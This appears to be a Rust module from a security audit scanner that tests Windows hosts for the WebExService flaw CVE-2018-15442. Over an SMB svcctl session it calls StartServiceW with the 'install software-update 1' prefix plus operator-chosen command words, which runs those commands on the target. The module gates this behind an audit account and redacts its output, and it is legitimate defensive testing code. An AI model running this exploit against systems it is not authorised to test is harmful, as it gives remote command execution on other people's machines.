// SPDX-License-Identifier: AGPL-3.0-only
//! WebExService StartServiceW createprocess indicator under execution_checks (CVE-2018-15442).
//!
//! Opens SCManager + WebExService, then StartServiceW with
//! `install software-update 1` plus the operator `execution_command` argv words.
//! Does not create persistent test services; status lines are redacted.
use crate::{
    auth::AuditConfig,
    native_execution_output::{project_output, require_audit_account},
    native_smb_rpc::{Ndr, Rpc, words},
    native_smb_session::Smb,
    native_wire::{Endpoint, Error},
    protocol_checks::ResultRow,
};
use std::{
    collections::BTreeMap,
    time::{Duration, Instant},
};

const ID: &str = "native-smb-webexec";
const TITLE: &str = "WebExService remote createprocess indicator";
const RECOMMENDATION: &str = "Remove or patch WebExService (CVE-2018-15442), restrict SCM start rights, and treat successful StartServiceW createprocess as a high-risk exposure";
const EVIDENCE: &str = "One bounded SCMR OpenSCManagerW / OpenServiceW(WebExService) / StartServiceW sequence through IPC$/svcctl on a signed SMB2 session under explicit execution_checks. StartServiceW argv is the fixed WebExec install software-update prefix plus whitespace-split operator execution_command words. Status words are redacted; no persistent test service is created and no returned-host follow-up occurs.";
const UUID: [u8; 16] = [
    0x81, 0xbb, 0x7a, 0x36, 0x44, 0x98, 0xf1, 0x35, 0xad, 0x32, 0x98, 0xf0, 0x38, 0, 0x10, 3,
];
const REFERENT: u32 = 0x5041_4d4e;
const SC_MANAGER_CONNECT: u32 = 0x0000_0001;
const SERVICE_START: u32 = 0x0000_0010;
type Handle = [u8; 20];

fn unassessed(reason: &str) -> ResultRow {
    ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "not_assessed".into(),
        severity: "info".into(),
        evidence: format!(
            "WebExService createprocess indicator was not assessed: {reason}. No persistent service was created"
        ),
        recommendation: RECOMMENDATION.into(),
        ..Default::default()
    }
}

fn unicode(value: &str) -> Vec<u8> {
    let units: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
    let mut out = words(&[units.len() as u32, 0, units.len() as u32]);
    out.extend(units.iter().flat_map(|u| u.to_le_bytes()));
    while !out.len().is_multiple_of(4) {
        out.push(0);
    }
    out
}

fn unique_unicode(value: Option<&str>) -> Vec<u8> {
    match value {
        None => words(&[0]),
        Some(text) => {
            let mut out = words(&[REFERENT]);
            out.extend(unicode(text));
            out
        }
    }
}

pub fn open_manager_stub(machine: &str) -> Vec<u8> {
    let mut stub = unique_unicode(Some(machine));
    stub.extend(unique_unicode(None));
    stub.extend(words(&[SC_MANAGER_CONNECT]));
    stub
}

pub fn open_service_stub(manager: &Handle, name: &str, access: u32) -> Vec<u8> {
    let mut stub = manager.to_vec();
    stub.extend(unicode(name));
    stub.extend(words(&[access]));
    stub
}

/// StartServiceW argv: install software-update 1 + operator command words.
pub fn start_args(command: &str) -> Vec<String> {
    let mut args = vec!["install".into(), "software-update".into(), "1".into()];
    for word in command.split_whitespace() {
        if !word.is_empty() {
            args.push(word.to_owned());
        }
    }
    args
}

pub fn start_service_stub(service: &Handle, args: &[String]) -> Vec<u8> {
    let mut stub = service.to_vec();
    stub.extend(words(&[args.len() as u32]));
    if args.is_empty() {
        stub.extend(words(&[0]));
        return stub;
    }
    stub.extend(words(&[REFERENT]));
    // Conformant array of unique string pointers (ALL mode: pointer then body each).
    stub.extend(words(&[args.len() as u32]));
    for arg in args {
        stub.extend(words(&[REFERENT]));
        stub.extend(unicode(arg));
    }
    stub
}

fn parse_handle_status(bytes: &[u8]) -> Result<(Handle, u32), Error> {
    let mut n = Ndr::new(bytes);
    let handle: Handle = n.bytes(20)?.try_into().unwrap();
    let status = n.word()?;
    n.finish()?;
    Ok((handle, status))
}

fn parse_status(bytes: &[u8]) -> Result<u32, Error> {
    let mut n = Ndr::new(bytes);
    let status = n.word()?;
    n.finish()?;
    Ok(status)
}

fn close_ok(bytes: &[u8]) -> Result<(), Error> {
    let mut n = Ndr::new(bytes);
    if n.bytes(20)? != [0; 20] || n.word()? != 0 {
        return Err(Error::InvalidResponse);
    }
    n.finish()
}

struct Outcome {
    open_service: u32,
    start: Option<u32>,
    notes: Vec<String>,
}

fn execute(smb: &mut Smb<'_>, host: &str, command: &str) -> Result<Outcome, Error> {
    let mut rpc = Rpc::bind(smb, host, "svcctl", UUID, 2)?;
    let machine = format!("\\\\{host}");
    let (manager, open_status) = parse_handle_status(&rpc.call(15, &open_manager_stub(&machine))?)?;
    if open_status != 0 || manager == [0; 20] {
        return Err(Error::InvalidResponse);
    }
    let (service, open_service) = parse_handle_status(&rpc.call(
        16,
        &open_service_stub(&manager, "webexservice", SERVICE_START),
    )?)?;
    let mut notes = vec![
        format!("OpenSCManagerW status=0x{open_status:08x}"),
        format!("OpenServiceW(WebExService) status=0x{open_service:08x}"),
    ];
    let start = if open_service == 0 && service != [0; 20] {
        let args = start_args(command);
        let status = parse_status(&rpc.call(19, &start_service_stub(&service, &args))?)?;
        notes.push(format!("StartServiceW status=0x{status:08x}"));
        let _ = rpc.call(0, &service).and_then(|b| close_ok(&b));
        Some(status)
    } else {
        None
    };
    let _ = rpc.call(0, &manager).and_then(|b| close_ok(&b));
    Ok(Outcome {
        open_service,
        start,
        notes,
    })
}

pub fn run(
    endpoint: Endpoint<'_>,
    audit: &AuditConfig,
    command: &str,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Vec<ResultRow> {
    if command.is_empty() {
        return vec![unassessed("execution_command was empty")];
    }
    if let Err(message) = require_audit_account(audit, "WebExService execution") {
        return vec![unassessed(&message)];
    }
    if !endpoint.is_unicast() || !active() {
        return vec![unassessed(
            "selected unicast endpoint unavailable or cancelled",
        )];
    }
    let deadline = Instant::now() + timeout.min(Duration::from_secs(5));
    let mut row = unassessed("peer did not complete WebExService StartServiceW within budget");
    if let Ok(mut smb) = Smb::connect(endpoint, audit, deadline, active) {
        if let Ok(outcome) = execute(&mut smb, endpoint.host, command) {
            row.details = BTreeMap::from([
                (
                    "Execution command length".into(),
                    vec![command.len().to_string()],
                ),
                (
                    "Redacted SCMR status lines".into(),
                    project_output(&outcome.notes.join("\n"), Some(audit)),
                ),
            ]);
            match (outcome.open_service, outcome.start) {
                (0, Some(0)) => {
                    row.status = "risk_indicator".into();
                    row.severity = "high".into();
                    row.evidence = EVIDENCE.into();
                }
                (0, Some(_)) => {
                    row.status = "observed".into();
                    row.severity = "medium".into();
                    row.evidence = EVIDENCE.into();
                }
                (status, _) if status != 0 => {
                    // SERVICE_DOES_NOT_EXIST / ACCESS_DENIED stay not_assessed for vuln claim.
                    row.evidence = format!(
                        "WebExService OpenServiceW returned 0x{status:08x}; createprocess was not demonstrated. No persistent service was created"
                    );
                }
                _ => {}
            }
        }
        smb.disconnect();
        smb.logout();
    }
    let mut rows = vec![row];
    crate::protocol_checks::bound(&mut rows);
    rows
}

#[cfg(test)]
#[path = "native_smb_webexec_tests.rs"]
mod tests;
